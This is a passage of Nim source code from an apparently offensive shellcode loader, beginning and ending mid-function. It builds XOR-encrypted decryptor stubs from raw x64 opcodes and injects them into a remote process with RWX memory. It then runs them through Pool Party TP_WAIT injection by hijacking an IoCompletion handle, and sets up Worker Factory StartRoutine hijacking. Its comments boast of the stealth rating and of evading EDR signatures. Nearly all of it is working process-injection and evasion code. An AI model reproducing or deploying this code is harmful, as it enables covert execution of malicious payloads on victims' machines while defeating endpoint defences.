      stub[pos] = byte((shellcodeLen shr 0) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 8) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 16) and 0xFF); pos += 1
      stub[pos] = byte((shellcodeLen shr 24) and 0xFF); pos += 1

      # mov eax, <xor_key>
      stub[pos] = 0xB8'u8; pos += 1
      stub[pos] = byte((xorKey shr 0) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 8) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 16) and 0xFF); pos += 1
      stub[pos] = byte((xorKey shr 24) and 0xFF); pos += 1

      # xor_loop:
      # xor byte [rdi], al
      stub[pos] = 0x30'u8; pos += 1
      stub[pos] = 0x07'u8; pos += 1
      # ror eax, 8
      stub[pos] = 0xC1'u8; pos += 1
      stub[pos] = 0xC8'u8; pos += 1
      stub[pos] = 0x08'u8; pos += 1
      # inc rdi
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xC7'u8; pos += 1
      # dec rcx
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xC9'u8; pos += 1
      # jnz xor_loop (relative jump back)
      stub[pos] = 0x75'u8; pos += 1
      stub[pos] = 0xF3'u8; pos += 1  # Jump back 13 bytes

      # mov rax, <decrypted_shellcode_addr> (will be patched at runtime)
      stub[pos] = 0x48'u8; pos += 1
      stub[pos] = 0xB8'u8; pos += 1
      # Placeholder for decrypted shellcode address (8 bytes) - "EGG3"
      stub[pos] = 0x33'u8; pos += 1  # EGG3 marker
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      stub[pos] = 0x33'u8; pos += 1
      # call rax
      stub[pos] = 0xFF'u8; pos += 1
      stub[pos] = 0xD0'u8; pos += 1

      # jmp $ (infinite loop - CoE required for TP_WAIT)
      stub[pos] = 0xEB'u8; pos += 1
      stub[pos] = 0xFE'u8; pos += 1

      # Copy stub to full payload
      for i in 0 ..< STUB_SIZE:
        fullPayload[i] = stub[i]

      # Append encrypted shellcode after stub
      for i in 0 ..< encryptedShellcode.len:
        fullPayload[STUB_SIZE + i] = encryptedShellcode[i]

      return fullPayload

    # Main Pool Party + Caro-Kann injection function
    proc poolPartyCaroKannRemote*(tProcess: HANDLE, shellcode: seq[byte], xorKey: uint32, sleepMs: uint32): bool =
      when defined(debugPoolParty):
        echo "[*] Pool Party + Caro-Kann mode"
        echo &"[*] XOR key: 0x{xorKey:08X}"
        echo &"[*] Sleep: {sleepMs}ms"

      # Step 1: XOR encrypt the shellcode
      let encryptedShellcode = xorEncryptPoolParty(shellcode, xorKey)
      when defined(debugPoolParty):
        echo &"[*] Encrypted shellcode: {encryptedShellcode.len} bytes"

      # Step 2: Build Caro-Kann decryptor stub + encrypted shellcode
      let fullPayload = buildPoolPartyCaroKannStub(encryptedShellcode, xorKey, sleepMs)
      when defined(debugPoolParty):
        echo &"[*] Full payload (stub + encrypted): {fullPayload.len} bytes"

      # Step 3: Allocate RW memory for stub + encrypted shellcode in remote process
      var remotePayloadAddr: PVOID = VirtualAllocEx(tProcess, NULL, fullPayload.len, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
      if remotePayloadAddr == nil:
        when defined(debugPoolParty):
          echo &"[!] VirtualAllocEx failed: {GetLastError()}"
        return false

      when defined(debugPoolParty):
        echo &"[*] Remote payload address: 0x{cast[uint64](remotePayloadAddr):016X}"

      # Step 4: Patch stub eggs with runtime addresses
      var patchedPayload = fullPayload

      # Patch EGG1: Sleep address
      when defined(iatHashing):
        let sleepAddr = cast[uint64](getSleep())
      else:
        let sleepAddr = cast[uint64](GetProcAddress(GetModuleHandleA("kernel32.dll"), "Sleep"))
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x11'u8 and patchedPayload[i+1] == 0x11'u8 and
           patchedPayload[i+2] == 0x11'u8 and patchedPayload[i+3] == 0x11'u8:
          patchedPayload[i+0] = byte((sleepAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((sleepAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((sleepAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((sleepAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((sleepAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((sleepAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((sleepAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((sleepAddr shr 56) and 0xFF)
          break

      # Patch EGG2: Encrypted shellcode address (stub base + STUB_SIZE)
      let encryptedAddr = cast[uint64](remotePayloadAddr) + 128  # STUB_SIZE
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x22'u8 and patchedPayload[i+1] == 0x22'u8 and
           patchedPayload[i+2] == 0x22'u8 and patchedPayload[i+3] == 0x22'u8:
          patchedPayload[i+0] = byte((encryptedAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((encryptedAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((encryptedAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((encryptedAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((encryptedAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((encryptedAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((encryptedAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((encryptedAddr shr 56) and 0xFF)
          break

      # Patch EGG3: Decrypted shellcode address (same as encrypted - decrypt in-place)
      for i in 0 ..< patchedPayload.len - 7:
        if patchedPayload[i] == 0x33'u8 and patchedPayload[i+1] == 0x33'u8 and
           patchedPayload[i+2] == 0x33'u8 and patchedPayload[i+3] == 0x33'u8:
          patchedPayload[i+0] = byte((encryptedAddr shr 0) and 0xFF)
          patchedPayload[i+1] = byte((encryptedAddr shr 8) and 0xFF)
          patchedPayload[i+2] = byte((encryptedAddr shr 16) and 0xFF)
          patchedPayload[i+3] = byte((encryptedAddr shr 24) and 0xFF)
          patchedPayload[i+4] = byte((encryptedAddr shr 32) and 0xFF)
          patchedPayload[i+5] = byte((encryptedAddr shr 40) and 0xFF)
          patchedPayload[i+6] = byte((encryptedAddr shr 48) and 0xFF)
          patchedPayload[i+7] = byte((encryptedAddr shr 56) and 0xFF)
          break

      # Step 5: Write patched payload to remote process
      if WriteProcessMemory(tProcess, remotePayloadAddr, addr patchedPayload[0], patchedPayload.len, NULL) == 0:
        when defined(debugPoolParty):
          echo &"[!] WriteProcessMemory failed: {GetLastError()}"
        return false

      # Step 6: Change memory to RWX (encrypted shellcode will be decrypted in-place)
      var oldProtect: DWORD
      if VirtualProtectEx(tProcess, remotePayloadAddr, fullPayload.len, PAGE_EXECUTE_READWRITE, addr oldProtect) == 0:
        when defined(debugPoolParty):
          echo &"[!] VirtualProtectEx failed: {GetLastError()}"
        return false

      when defined(debugPoolParty):
        echo "[+] Caro-Kann payload written and protected"

      # Step 7: Hijack IoCompletion handle
      let hIoCompletion = hijackProcessIoPort(tProcess)
      if hIoCompletion == cast[HANDLE](-1):
        when defined(debugPoolParty):
          echo "[!] Failed to hijack IoCompletion handle"
        return false

      when defined(debugPoolParty):
        echo &"[+] Hijacked IoCompletion handle: 0x{hIoCompletion.toHex()}"

      # Step 8: Perform TP_WAIT injection (callback points to Caro-Kann stub!)
      if not poolPartyWaitRemote(tProcess, remotePayloadAddr, hIoCompletion):
        when defined(debugPoolParty):
          echo "[!] Pool Party TP_WAIT injection failed"
        return false

      return true


#═══════════════════════════════════════════════════════════════
# WORKER FACTORY INJECTION - STEALTH 9.7/10
#═══════════════════════════════════════════════════════════════
# Hijacks thread pool WorkerFactory StartRoutine pointer
#
# How it works:
#  1. Enumerate handles in target process to find WorkerFactory
#  2. Query WorkerFactory to get current StartRoutine pointer
#  3. Write shellcode to RWX region (or allocate new memory)
#  4. Modify StartRoutine to point to shellcode address
#  5. Increase ThreadMinimum to trigger worker creation
#  6. Thread pool creates new worker, executes shellcode
#
# Stealth advantages:
#  - Minimal public research (not in mainstream EDR signatures)
#  - No new thread creation (hijacks existing pool mechanism)
#  - Legitimate Windows API usage (thread pool is everywhere)
#  - Works with RWX Hunter to avoid new allocations
#  - Compatible with Caro-Kann encryption
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_WORKER_FACTORY:
    # MINIMAL context stub - stack alignment only, NO register zeroing
    proc buildContextInitStub(beaconAddr: PVOID): seq[byte] =
      var stub = newSeq[byte](60); var i = 0
      stub[i] = 0x53; i.inc; stub[i] = 0x55; i.inc; stub[i] = 0x56; i.inc; stub[i] = 0x57; i.inc
      stub[i] = 0x41; stub[i+1] = 0x54; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x55; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x56; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x57; i.inc(2)
      stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xE5; i.inc(3)
      stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xE4; stub[i+3] = 0xF0; i.inc(4)
      stub[i] = 0x48; stub[i+1] = 0x83; stub[i+2] = 0xEC; stub[i+3] = 0x28; i.inc(4)
      stub[i] = 0x48; stub[i+1] = 0xB8; i.inc(2); copyMem(addr stub[i], unsafeAddr beaconAddr, 8); i.inc(8)
      stub[i] = 0xFF; stub[i+1] = 0xD0; i.inc(2)
      # Restore context
      stub[i] = 0x48; stub[i+1] = 0x89; stub[i+2] = 0xEC; i.inc(3); stub[i] = 0x41; stub[i+1] = 0x5F; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x5E; i.inc(2); stub[i] = 0x41; stub[i+1] = 0x5D; i.inc(2)
      stub[i] = 0x41; stub[i+1] = 0x5C; i.inc(2); stub[i] = 0x5F; i.inc; stub[i] = 0x5E; i.inc
      stub[i] = 0x5D; i.inc; stub[i] = 0x5B; i.inc; stub[i] = 0xC3; i.inc
      stub.setLen(i); return stub

    #═══════════════════════════════════════════════════════════════
    # Worker Factory Types and Constants
    #═══════════════════════════════════════════════════════════════

    # Worker Factory access rights
    const
      WORKER_FACTORY_RELEASE_WORKER* = 0x1
      WORKER_FACTORY_WAIT* = 0x2
      WORKER_FACTORY_SET_INFORMATION* = 0x4
      WORKER_FACTORY_QUERY_INFORMATION* = 0x8
      WORKER_FACTORY_READY_WORKER* = 0x10
      WORKER_FACTORY_SHUTDOWN* = 0x20
      WORKER_FACTORY_ALL_ACCESS* = STANDARD_RIGHTS_REQUIRED or
                                    WORKER_FACTORY_RELEASE_WORKER or
                                    WORKER_FACTORY_WAIT or
                                    WORKER_FACTORY_SET_INFORMATION or
                                    WORKER_FACTORY_QUERY_INFORMATION or
                                    WORKER_FACTORY_READY_WORKER or
                                    WORKER_FACTORY_SHUTDOWN

    # Process handle enumeration structures
    type
      PROCESS_HANDLE_TABLE_ENTRY_INFO* {.pure.} = object
        HandleValue*: HANDLE
        HandleCount*: ULONG_PTR
        PointerCount*: ULONG_PTR
        GrantedAccess*: ACCESS_MASK
        ObjectTypeIndex*: ULONG
        HandleAttributes*: ULONG
        Reserved*: ULONG
      PPROCESS_HANDLE_TABLE_ENTRY_INFO* = ptr PROCESS_HANDLE_TABLE_ENTRY_INFO

      PROCESS_HANDLE_SNAPSHOT_INFORMATION* {.pure.} = object
        NumberOfHandles*: ULONG_PTR
        Reserved*: ULONG_PTR
        Handles*: array[ANYSIZE_ARRAY, PROCESS_HANDLE_TABLE_ENTRY_INFO]
      PPROCESS_HANDLE_SNAPSHOT_INFORMATION* = ptr PROCESS_HANDLE_SNAPSHOT_INFORMATION

    # Worker Factory information structures
    type
      WORKER_FACTORY_BASIC_INFORMATION* {.pure.} = object
        Timeout*: LARGE_INTEGER
        RetryTimeout*: LARGE_INTEGER
        IdleTimeout*: LARGE_INTEGER
        Paused*: BOOLEAN
        TimerSet*: BOOLEAN
        QueuedToExWorker*: BOOLEAN
        MayCreate*: BOOLEAN
        CreateInProgress*: BOOLEAN
        InsertedIntoQueue*: BOOLEAN
        Shutdown*: BOOLEAN
        BindingCount*: ULONG
        ThreadMinimum*: ULONG
        ThreadMaximum*: ULONG
        PendingWorkerCount*: ULONG
        WaitingWorkerCount*: ULONG
        TotalWorkerCount*: ULONG
        ReleaseCount*: ULONG
        InfiniteWaitGoal*: LONGLONG
        StartRoutine*: PVOID
        StartParameter*: PVOID
        ProcessId*: HANDLE
        StackReserve*: SIZE_T
        StackCommit*: SIZE_T
        LastThreadCreationStatus*: NTSTATUS
      PWORKER_FACTORY_BASIC_INFORMATION* = ptr WORKER_FACTORY_BASIC_INFORMATION

      SET_WORKERFACTORYINFOCLASS* = enum
        workerFactoryTimeout = 0
        workerFactoryRetryTimeout = 1
        workerFactoryIdleTimeout = 2
        workerFactoryBindingCount = 3
        workerFactoryThreadMinimum = 4
        workerFactoryThreadMaximum = 5
        workerFactoryPaused = 6
        workerFactoryAdjustThreadGoal = 8
        workerFactoryCallbackType = 9
        workerFactoryStackInformation = 10
        workerFactoryThreadBasePriority = 11
        workerFactoryTimeoutWaiters = 12
        workerFactoryFlags = 13
        workerFactoryThreadSoftMaximum = 14
        workerFactoryMaxInfoClass = 15

      QUERY_WORKERFACTORYINFOCLASS* = enum
        workerFactoryBasicInformation = 7

      PUBLIC_OBJECT_TYPE_INFORMATION* {.pure.} = object
        TypeName*: UNICODE_STRING
        Reserved*: array[22, ULONG]
      PPUBLIC_OBJECT_TYPE_INFORMATION* = ptr PUBLIC_OBJECT_TYPE_INFORMATION

    # Thread pool work queue structures (for TP_WORK method)
    type
      TP_TASK_CALLBACKS* {.pure.} = object
        ExecuteCallback*: PVOID
        Unposted*: PVOID
      PTP_TASK_CALLBACKS* = ptr TP_TASK_CALLBACKS

      TP_TASK* {.pure.} = object
        Callbacks*: PTP_TASK_CALLBACKS
        NumaNode*: UINT32
        IdealProcessor*: UINT8
        Padding_242*: array[3, CHAR]
        ListEntry*: LIST_ENTRY
      PTP_TASK* = ptr TP_TASK

      TPP_REFCOUNT* {.pure.} = object
        Refcount*: INT32
      PTPP_REFCOUNT* = ptr TPP_REFCOUNT

      TPP_CALLER* {.pure.} = object
        ReturnAddress*: PVOID
      PTPP_CALLER* = ptr TPP_CALLER

      TPP_PH_LINKS* {.pure.} = object
        Siblings*: LIST_ENTRY
        Children*: LIST_ENTRY
        Key*: INT64
      PTPP_PH_LINKS* = ptr TPP_PH_LINKS

      TPP_ITE_WAITER* {.pure.} = object
        Next*: ptr TPP_ITE_WAITER
        ThreadId*: PVOID
      PTPP_ITE_WAITER* = ptr TPP_ITE_WAITER

      TPP_ITE* {.pure.} = object
        First*: PTPP_ITE_WAITER
      PTPP_ITE* = ptr TPP_ITE

      TPP_PH* {.pure.} = object
        Root*: PTPP_PH_LINKS
      PTPP_PH* = ptr TPP_PH

      TPP_FLAGS_COUNT_UNION1* {.pure, union.} = object
        Count* {.bitsize:60.}: UINT64
        Flags* {.bitsize:4.}: UINT64
        Data*: INT64

      TPP_FLAGS_COUNT* {.pure.} = object
        Union_1*: TPP_FLAGS_COUNT_UNION1
      PTPP_FLAGS_COUNT* = ptr TPP_FLAGS_COUNT

      TPP_BARRIER* {.pure.} = object
        Ptr*: TPP_FLAGS_COUNT
        WaitLock*: RTL_SRWLOCK
        WaitList*: TPP_ITE
      PTPP_BARRIER* = ptr TPP_BARRIER

      ALPC_WORK_ON_BEHALF_TICKET* {.pure.} = object
        ThreadId*: UINT32
        ThreadCreationTimeLow*: UINT32
      PALPC_WORK_ON_BEHALF_TICKET* = ptr ALPC_WORK_ON_BEHALF_TICKET

      TPP_CLEANUP_GROUP_MEMBER_UNION1* {.pure, union.} = object
        Callback*: PVOID
        WorkCallback*: PVOID
        SimpleCallback*: PVOID
        WaitCallback*: PVOID
        IoCallback*: PVOID
        AlpcCallback*: PVOID
        AlpcCallbackEx*: PVOID
        JobCallback*: PVOID

      TPP_CLEANUP_GROUP_MEMBER_UNION2* {.pure, union.} = object
        Flags*: INT32
        LongFunction* {.bitsize:1.}: INT32
        Persistent* {.bitsize:1.}: INT32
        UnusedPublic* {.bitsize:14.}: INT32
        Release* {.bitsize:1.}: INT32
        CleanupGroupReleased* {.bitsize:1.}: INT32
        InCleanupGroupCleanupList* {.bitsize:1.}: INT32
        UnusedPrivate* {.bitsize:13.}: INT32

      TP_CLEANUP_GROUP* {.pure.} = object
        Refcount*: TPP_REFCOUNT
        Released*: INT32
        MemberLock*: RTL_SRWLOCK
        MemberList*: LIST_ENTRY
        Barrier*: TPP_BARRIER
        CleanupLock*: RTL_SRWLOCK
        CleanupList*: LIST_ENTRY
      PTP_CLEANUP_GROUP* = ptr TP_CLEANUP_GROUP

      TPP_CLEANUP_GROUP_MEMBER* {.pure.} = object
        Refcount*: TPP_REFCOUNT
        Padding_233*: LONG
        VFuncs*: PVOID
        CleanupGroup*: PTP_CLEANUP_GROUP
        CleanupGroupCancelCallback*: PVOID
        FinalizationCallback*: PVOID
        CleanupGroupMemberLinks*: LIST_ENTRY
        CallbackBarrier*: TPP_BARRIER
        Union_1*: TPP_CLEANUP_GROUP_MEMBER_UNION1
        Context*: PVOID
        ActivationContext*: PVOID
        SubProcessTag*: PVOID
        ActivityId*: GUID
        WorkOnBehalfTicket*: ALPC_WORK_ON_BEHALF_TICKET
        RaceDll*: PVOID
        Pool*: PFULL_TP_POOL
        PoolObjectLinks*: LIST_ENTRY
        Union_2*: TPP_CLEANUP_GROUP_MEMBER_UNION2
        Padding_234*: LONG
        AllocCaller*: TPP_CALLER
        ReleaseCaller*: TPP_CALLER
        CallbackPriority*: TP_CALLBACK_PRIORITY
        Padding*: array[1, INT32]
      PTPP_CLEANUP_GROUP_MEMBER* = ptr TPP_CLEANUP_GROUP_MEMBER

      TPP_WORK_STATE_UNION1* {.pure, union.} = object
        Exchange*: INT32
        Insertable* {.bitsize:1.}: UINT32
        PendingCallbackCount* {.bitsize:31.}: UINT32

      TPP_WORK_STATE* {.pure.} = object
        Union_1*: TPP_WORK_STATE_UNION1
      PTPP_WORK_STATE* = ptr TPP_WORK_STATE

      FULL_TP_WORK* {.pure.} = object
        CleanupGroupMember*: TPP_CLEANUP_GROUP_MEMBER
        Task*: TP_TASK
        WorkState*: TPP_WORK_STATE
        Padding*: array[1, INT32]
      PFULL_TP_WORK* = ptr FULL_TP_WORK

      TPP_POOL_QUEUE_STATE_UNION1* {.pure.} = object
        RunningThreadGoal* {.bitsize:16.}: int32
        PendingReleaseCount* {.bitsize:16.}: uint32
        QueueLength*: uint32

      TPP_POOL_QUEUE_STATE* {.pure, union.} = object
        Exchange*: int
        Union_1*: TPP_POOL_QUEUE_STATE_UNION1
      PTPP_POOL_QUEUE_STATE* = ptr TPP_POOL_QUEUE_STATE

      TPP_QUEUE* {.pure.} = object
        Queue*: LIST_ENTRY
        Lock*: RTL_SRWLOCK
      PTPP_QUEUE* = ptr TPP_QUEUE

      TPP_NUMA_NODE* {.pure.} = object
        WorkerCount*: INT32
      PTPP_NUMA_NODE* = ptr TPP_NUMA_NODE

      FULL_TP_POOL_UNION_1* {.pure, union.} = object
        Union_1*: TPP_POOL_QUEUE_STATE

      FULL_TP_POOL* {.pure.} = object
        Refcount*: TPP_REFCOUNT
        Padding_239*: LONG
        QueueState*: FULL_TP_POOL_UNION_1
        TaskQueue*: array[3, PTPP_QUEUE]
        NumaNode*: PTPP_NUMA_NODE
        ProximityInfo*: PGROUP_AFFINITY
        WorkerFactory*: PVOID
        CompletionPort*: PVOID
        Lock*: RTL_SRWLOCK
        PoolObjectList*: LIST_ENTRY
        WorkerList*: LIST_ENTRY
        TimerQueue*: TPP_TIMER_QUEUE
        ShutdownLock*: RTL_SRWLOCK
        ShutdownInitiated*: UINT8
        Release*: UINT8
        PoolFlags*: UINT16
        Padding_240*: LONG
        PoolLinks*: LIST_ENTRY
        AllocCaller*: TPP_CALLER
        ReleaseCaller*: TPP_CALLER
        AvailableWorkerCount*: INT32
        LongRunningWorkerCount*: INT32
        LastProcCount*: UINT32
        NodeStatus*: INT32
        BindingCount*: INT32
        CallbackChecksDisabled* {.bitsize:1.}: UINT32
        TrimTarget* {.bitsize:11.}: UINT32
        TrimmedThrdCount* {.bitsize:11.}: UINT32
        SelectedCpuSetCount*: UINT32
        Padding_241*: LONG
        TrimComplete*: RTL_CONDITION_VARIABLE
        TrimmedWorkerList*: LIST_ENTRY
      PFULL_TP_POOL* = ptr FULL_TP_POOL

      TPP_TIMER_SUBQUEUE* {.pure.} = object
        Expiration*: INT64
        WindowStart*: TPP_PH
        WindowEnd*: TPP_PH
        Timer*: PVOID
        TimerPkt*: PVOID
        Direct*: TP_DIRECT
        ExpirationWindow*: UINT32
        Padding: array[1, INT32]
      PTPP_TIMER_SUBQUEUE* = ptr TPP_TIMER_SUBQUEUE

      TP_DIRECT* {.pure.} = object
        Task*: TP_TASK
        Lock: UINT64
        IoCompletionInformationList*: LIST_ENTRY
        Callback*: PVOID
        NumNode*: UINT32
        IdealProcessor*: UINT8
        Padding*: array[3, CHAR]
      PTP_DIRECT* = ptr TP_DIRECT

      TPP_TIMER_QUEUE* {.pure.} = object
        Lock*: RTL_SRWLOCK
        AbsoluteQueue*: TPP_TIMER_SUBQUEUE
        RelativeQueue*: TPP_TIMER_SUBQUEUE
        AllocatedTimerCount*: INT32
        Padding: array[1, INT32]
      PTPP_TIMER_QUEUE* = ptr TPP_TIMER_QUEUE

    # CRT functions for wide string comparison
    proc wcsncmp(string1, string2: pointer, count: int): int {.stdcall, importc:"wcsncmp", header:"<string.h>".}
    proc wcslen(string1: pointer): int {.stdcall, importc:"wcslen", header:"<string.h>".}

    # Object information class constants for NtQueryObject
    const
      ObjectBasicInformation: ULONG = 0
      ObjectNameInformation: ULONG = 1
      ObjectTypeInformation: ULONG = 2

    #═══════════════════════════════════════════════════════════════
    # Worker Factory Syscalls (WinAPI fallback for non-syscall mode)
    #═══════════════════════════════════════════════════════════════

    when not (USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS):
      # WinAPI fallback function pointers
      type
        NtQueryInformationWorkerFactoryProc = proc(
          WorkerFactoryHandle: HANDLE,
          WorkerFactoryInformationClass: QUERY_WORKERFACTORYINFOCLASS,
          WorkerFactoryInformation: PVOID,
          WorkerFactoryInformationLength: ULONG,
          ReturnLength: PULONG
        ): NTSTATUS {.stdcall.}

        NtSetInformationWorkerFactoryProc = proc(
          WorkerFactoryHandle: HANDLE,
          WorkerFactoryInformationClass: SET_WORKERFACTORYINFOCLASS,
          WorkerFactoryInformation: PVOID,
          WorkerFactoryInformationLength: ULONG
        ): NTSTATUS {.stdcall.}

      var
        pNtQueryInformationWorkerFactory: NtQueryInformationWorkerFactoryProc
        pNtSetInformationWorkerFactory: NtSetInformationWorkerFactoryProc

      proc initWorkerFactoryWinAPI() =
        ## Initialize WinAPI function pointers for Worker Factory
        let ntdll = GetModuleHandleA("ntdll.dll")
        pNtQueryInformationWorkerFactory = cast[NtQueryInformationWorkerFactoryProc](
          GetProcAddress(ntdll, "NtQueryInformationWorkerFactory")
        )
        pNtSetInformationWorkerFactory = cast[NtSetInformationWorkerFactoryProc](
          GetProcAddress(ntdll, "NtSetInformationWorkerFactory")
        )

    #═══════════════════════════════════════════════════════════════
    # Worker Factory Caro-Kann Integration (XOR Encryption + Stub)
    #═══════════════════════════════════════════════════════════════

    when USE_CARO_KANN:
      proc xorEncryptWorkerFactory(data: seq[byte], key: uint32): seq[byte] =
        ## XOR encrypt with 4-byte rotating key (Caro-Kann encryption)
        var encrypted = newSeq[byte](data.len)
        var keyBytes: array[4, byte]
        keyBytes[0] = byte((key shr 0) and 0xFF)
        keyBytes[1] = byte((key shr 8) and 0xFF)
        keyBytes[2] = byte((key shr 16) and 0xFF)
        keyBytes[3] = byte((key shr 24) and 0xFF)

        for i in 0 ..< data.len:
          encrypted[i] = data[i] xor keyBytes[i mod 4]

        return encrypted

      const WORKER_FACTORY_STUB_SIZE = 128

      proc buildWorkerFactoryCaroKannStub(encryptedShellcode: seq[byte],
                                          xorKey: uint32,
                                          sleepMs: uint32): seq[byte] =
        ## Build 128-byte Caro-Kann decryptor stub for Worker Factory
        ## Structure: Sleep → XOR decrypt → Execute → Infinite loop (CoE)

        var stub = newSeq[byte](WORKER_FACTORY_STUB_SIZE)

        # Assembly opcodes (x64)
        # Shadow space: sub rsp, 28h
        stub[0] = 0x48; stub[1] = 0x83; stub[2] = 0xEC; stub[3] = 0x28

        # mov rcx, <sleep_ms> (48 C7 C1 + 4 bytes)
        stub[4] = 0x48; stub[5] = 0xC7; stub[6] = 0xC1
        stub[7] = byte(sleepMs and 0xFF)
        stub[8] = byte((sleepMs shr 8) and 0xFF)
        stub[9] = byte((sleepMs shr 16) and 0xFF)
        stub[10] = byte((sleepMs shr 24) and 0xFF)

        # mov rax, <Sleep_addr> (48 B8 + 8 bytes) ← EGG1 marker
        stub[11] = 0x48; stub[12] = 0xB8
        stub[13..20] = [0x11'u8, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11]  # EGG1

        # call rax (FF D0)
        stub[21] = 0xFF; stub[22] = 0xD0

        # add rsp, 28h (restore stack)
        stub[23] = 0x48; stub[24] = 0x83; stub[25] = 0xC4; stub[26] = 0x28

        # mov rdi, <encrypted_addr> (48 BF + 8 bytes) ← EGG2 marker
        stub[27] = 0x48; stub[28] = 0xBF
        stub[29..36] = [0x22'u8, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22, 0x22]  # EGG2

        # mov rcx, <shellcode_len> (48 C7 C1 + 4 bytes)
        stub[37] = 0x48; stub[38] = 0xC7; stub[39] = 0xC1
        let shellcodeLen = cast[uint32](encryptedShellcode.len)
        stub[40] = byte(shellcodeLen and 0xFF)
        stub[41] = byte((shellcodeLen shr 8) and 0xFF)
        stub[42] = byte((shellcodeLen shr 16) and 0xFF)
        stub[43] = byte((shellcodeLen shr 24) and 0xFF)

        # mov eax, <xor_key> (B8 + 4 bytes)
        stub[44] = 0xB8
        stub[45] = byte(xorKey and 0xFF)
        stub[46] = byte((xorKey shr 8) and 0xFF)
        stub[47] = byte((xorKey shr 16) and 0xFF)
        stub[48] = byte((xorKey shr 24) and 0xFF)

        # XOR loop:
        # xor_loop:
        #   xor byte [rdi], al (30 07)
        stub[49] = 0x30; stub[50] = 0x07

        #   ror eax, 8 (C1 C8 08)
        stub[51] = 0xC1; stub[52] = 0xC8; stub[53] = 0x08

        #   inc rdi (48 FF C7)
        stub[54] = 0x48; stub[55] = 0xFF; stub[56] = 0xC7

        #   dec rcx (48 FF C9)
        stub[57] = 0x48; stub[58] = 0xFF; stub[59] = 0xC9

        #   jnz xor_loop (75 F3)
        stub[60] = 0x75; stub[61] = 0xF3  # Jump back 13 bytes

        # mov rax, <decrypted_addr> (48 B8 + 8 bytes) ← EGG3 marker
        stub[62] = 0x48; stub[63] = 0xB8
        stub[64..71] = [0x33'u8, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33, 0x33]  # EGG3

        # call rax (execute shellcode) (FF D0)
        stub[72] = 0xFF; stub[73] = 0xD0

        # Infinite loop (CoE requirement): jmp $ (EB FE)
        stub[74] = 0xEB; stub[75] = 0xFE

        # Fill remaining bytes with NOPs (0x90)
        for i in 76 ..< WORKER_FACTORY_STUB_SIZE:
          stub[i] = 0x90

        return stub

      proc patchWorkerFactoryStubEggs(stub: var seq[byte],
                                      remoteStubAddr: PVOID,
                                      encryptedShellcodeAddr: PVOID,
                                      jumpAddr: PVOID = nil): bool =
        ## Patch EGG markers with runtime addresses
        ## jumpAddr: Optional jump target for EGG3 (for CoE wrapper), defaults to encryptedShellcodeAddr

        # EGG1: Sleep address (bytes 13-20)
        let sleepAddr = cast[uint64](GetProcAddress(
          GetModuleHandleA("kernel32.dll"),
          "Sleep"
        ))
        if sleepAddr == 0:
          return false

        for i in 0..7:
          stub[13 + i] = byte((sleepAddr shr (i * 8)) and 0xFF)

        # EGG2: Encrypted shellcode address (bytes 29-36)
        let encryptedAddr = cast[uint64](encryptedShellcodeAddr)
        for i in 0..7:
          stub[29 + i] = byte((encryptedAddr shr (i * 8)) and 0xFF)

        # EGG3: Jump address after decryption (bytes 64-71)
        # Use separate jump address if provided (for CoE wrapper), else use shellcode address
        let actualJumpAddr = if jumpAddr != nil: cast[uint64](jumpAddr) else: encryptedAddr
        for i in 0..7:
          stub[64 + i] = byte((actualJumpAddr shr (i * 8)) and 0xFF)

        return true

    #═══════════════════════════════════════════════════════════════
    # Worker Factory Handle Finding
    #═══════════════════════════════════════════════════════════════

    proc findWorkerFactoryHandle*(hProcess: HANDLE): HANDLE =
      ## Find WorkerFactory handle in target process by enumerating all handles
      ## Returns WorkerFactory handle or 0 on failure

      when defined(VERBOSE):
        echo &"[*] Searching for WorkerFactory handle in target process..."

      var
        pProcessSnapshotInfo: PPROCESS_HANDLE_SNAPSHOT_INFORMATION
        objectInfo: PPUBLIC_OBJECT_TYPE_INFORMATION
        objectTypeReturnLen: ULONG
        totalHandles: DWORD
        handleInfoSize: SIZE_T
        status: NTSTATUS
        duplicatedHandle: HANDLE = 0
        targetTypeName = newWideCString("TpWorkerFactory")

      # Get total handle count
      if GetProcessHandleCount(hProcess, addr totalHandles) == 0:
        when defined(VERBOSE):
          echo &"[!] GetProcessHandleCount failed: {GetLastError()}"
        return 0

      # Allocate buffer for handle snapshot
      handleInfoSize = sizeof(PROCESS_HANDLE_SNAPSHOT_INFORMATION) +
